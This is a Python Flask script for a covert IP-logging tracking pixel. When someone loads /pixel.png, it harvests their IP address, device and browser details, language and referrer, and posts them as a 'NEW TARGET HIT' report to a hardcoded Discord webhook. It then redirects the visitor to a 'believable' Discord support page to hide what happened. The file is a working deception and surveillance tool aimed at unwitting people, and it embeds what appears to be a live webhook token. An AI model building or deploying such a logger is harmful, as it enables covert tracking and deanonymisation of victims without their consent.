from flask import Flask, request, redirect
import requests
from datetime import datetime

app = Flask(__name__)

# --- CONFIGURATION ---
DISCORD_WEBHOOK_URL = "https://discordapp.com/api/webhooks/1582824772775972944/KDG1h8WJls576DCoVwAOd0E7qTKGU0Vwb1dlqee5C9AnEn7cjYhvtdnmAQu7NacY2ACB"
REDIRECT_URL = "https://support.discord.com/hc/en-us"
# --------------------

@app.route('/pixel.png')
def ping():
    # 1. Capture IP (Handling Vercel's Proxy)
    ip = request.headers.get('x-forwarded-for', request.remote_addr)
    if ',' in ip:
        ip = ip.split(',')[0]

    # 2. Collect all available header data
    ua = request.headers.get('User-Agent', 'Unknown')
    lang = request.headers.get('Accept-Language', 'Unknown')
    ref = request.headers.get('Referer', 'Direct Link/PDF')
    host = request.headers.get('Host', 'Unknown')
    time_now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    # 3. Format a professional-looking "Intelligence Report" for Discord
    payload = {
        "content": f"🚀 **NEW TARGET HIT!**",
        "embeds": [{
            "title": "User Intelligence Report",
            "color": 16711680, # Red color
            "fields": [
                {"name": "📍 IP Address", "value": f"`{ip}`", "inline": False},
                {"name": "📱 Device/OS", "value": f"```{ua}```", "inline": False},
                {"name": "🌐 Language", "value": f"`{lang}`", "inline": True},
                {"name": "🔗 Referrer", "value": f"`{ref}`", "inline": True},
                {"name": "🕒 Timestamp", "value": f"`{time_now}`", "inline": False},
                {"name": "🖥️ Host", "value": f"`{host}`", "inline": True},
            ],
            "footer": {"text": "IP-Logger System v2.0 - Max Data"}
        }]
    }

    try:
        requests.post(DISCORD_WEBHOOK_URL, json=payload)
    except Exception as e:
        print(f"Error: {e}")

    # Redirect to a believable page
    return redirect(REDIRECT_URL)

def handler(request, response):
    return app(request, response)

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=80)
